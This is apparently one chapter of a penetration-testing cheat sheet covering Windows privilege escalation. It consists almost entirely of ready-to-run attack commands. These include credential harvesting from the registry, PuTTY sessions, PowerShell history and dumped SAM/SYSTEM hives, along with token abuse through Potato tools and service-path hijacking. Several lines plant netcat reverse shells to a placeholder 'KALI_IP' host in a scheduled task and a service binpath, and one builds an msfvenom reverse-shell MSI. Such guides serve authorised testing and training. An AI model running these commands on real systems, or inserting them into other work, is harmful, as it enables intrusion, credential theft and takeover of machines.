# 11 — Windows Privilege Escalation

[← Back to index](README.md)

## 11.1 Automated Enumeration

```powershell
# WinPEAS — most comprehensive
.\winPEASx64.exe
.\winPEASx64.exe windowscreds filesinfo 2>$null | Out-File C:\Temp\winpeas.txt

# PowerUp — PowerShell privesc module
Import-Module .\PowerUp.ps1
Invoke-AllChecks

# Seatbelt
.\Seatbelt.exe -group=all
```

## 11.2 Manual Enumeration Checklist

```powershell
# Identity and privileges
whoami /all
whoami /priv
net user %USERNAME%
net localgroup administrators

cmdkey /list
runas /savecred /user:admin cmd.exe 

# IIS Configuration 
type C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Config\web.config | findstr connectionString

# System info
systeminfo
systeminfo | findstr /i 'OS Name OS Version Hotfix'

# Services
Get-Service | Where-Object {$_.Status -eq 'Running'}
wmic service get name,displayname,pathname,startmode | findstr /i auto

# Scheduled tasks
schtasks /query /tn vulntask /fo list /v
# example 
icacls C:\tasks\schtask.bat
echo C:\tools\nc64.exe -e cmd.exe KALI_IP 4444 > C:\tasks\schtask.bat

nc -lvnp 4444 # kali
schtasks /run /tn vulntask

# List writable files and directories in user profiles
Get-ChildItem -Path C:\Users -Recurse -ErrorAction SilentlyContinue -Force

schtasks /query /fo LIST /v | findstr /i 'task name run as task to run'

# Interesting files
dir /s /b C:\*.txt C:\*.xml C:\*.conf C:\*.ini 2>nul | findstr /i pass
reg query HKLM /f password /t REG_SZ /s
reg query 'HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon'

# AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated

# Network
ipconfig /all && netstat -ano

# Retrieve Credentials from PuTTY
reg query HKEY_CURRENT_USER\Software\SimonTatham\PuTTY\Sessions\ /f "Proxy" /s

# Powershell
foreach($user in ((ls C:\users).fullname)){cat "$user\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt" -ErrorAction SilentlyContinue}
```

## 11.3 Token Privilege Abuse

| Privilege | Exploit | Tool |
|-----------|---------|------|
| SeImpersonatePrivilege | Potato attacks (JuicyPotatoNG, PrintSpoofer, GodPotato) | `JuicyPotatoNG.exe`, `PrintSpoofer.exe` |
| SeAssignPrimaryToken | Same as SeImpersonatePrivilege | `JuicyPotatoNG.exe` |
| SeBackupPrivilege | Read any file — grab NTDS.dit + SYSTEM hive | `reg save` / `robocopy /b` |
| SeDebugPrivilege | Dump LSASS memory for credentials | comsvcs.dll MiniDump |
| SeTakeOwnership | Take ownership of any file/object | `takeown` + `icacls` |
| SeLoadDriver | Load malicious kernel driver | Custom driver exploit |
| SeManageVolume | SeManageVolumeExploit | SeManageVolumeExploit.exe | 

```powershell
C:\Users\Name\Desktop> reg save HKLM\SAM SAM
C:\Users\Name\Desktop> reg save HKLM\SYSTEM SYSTEM

# Then download to Kali and crack 
$ impacket-secretsdump -sam SAM -system SYSTEM LOCAL
```

```powershell
# Check privileges
whoami /priv

# JuicyPotatoNG (SeImpersonatePrivilege)
.\JuicyPotatoNG.exe -t * -p 'C:\Windows\System32\cmd.exe' -a '/c whoami > C:\Temp\out.txt'
.\JuicyPotatoNG.exe -t * -p 'C:\Temp\shell.exe'

# PrintSpoofer (SeImpersonatePrivilege — Windows 10/Server 2019)
.\PrintSpoofer.exe -i -c cmd
.\PrintSpoofer.exe -c 'C:\Temp\shell.exe'

# GodPotato (universal — Windows Server 2012-2022)
.\GodPotato.exe -cmd 'C:\Temp\shell.exe'
```

## 11.4 Service Exploitation

```powershell
# Unquoted service path
wmic service get name,pathname | findstr /i auto | findstr /v C:\Windows | findstr /v '"'

# Weak service permissions
.\accesschk.exe /accepteula -uwcqv * 2>nul
Get-ModifiableService | Format-List *

# Modify service binpath
sc.exe config VulnService binpath= 'C:\Temp\shell.exe'
sc.exe stop VulnService && sc.exe start VulnService

# 
upload nc.exe
sc.exe config VSS binpath="C:\windows\system32\cmd.exe /c C:\Users\Name\Desktop\nc.exe -e cmd KALI_IP 9001"

# AlwaysInstallElevated -> MSI payload
# msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f msi -o privesc.msi
msiexec /quiet /qn /i C:\Temp\privesc.msi
```

---

[← Prev: 10 — Linux Privilege Escalation](11-linux-privilege-escalation.md) | [Next: 12 — Password Attacks →](13-password-attacks.md)
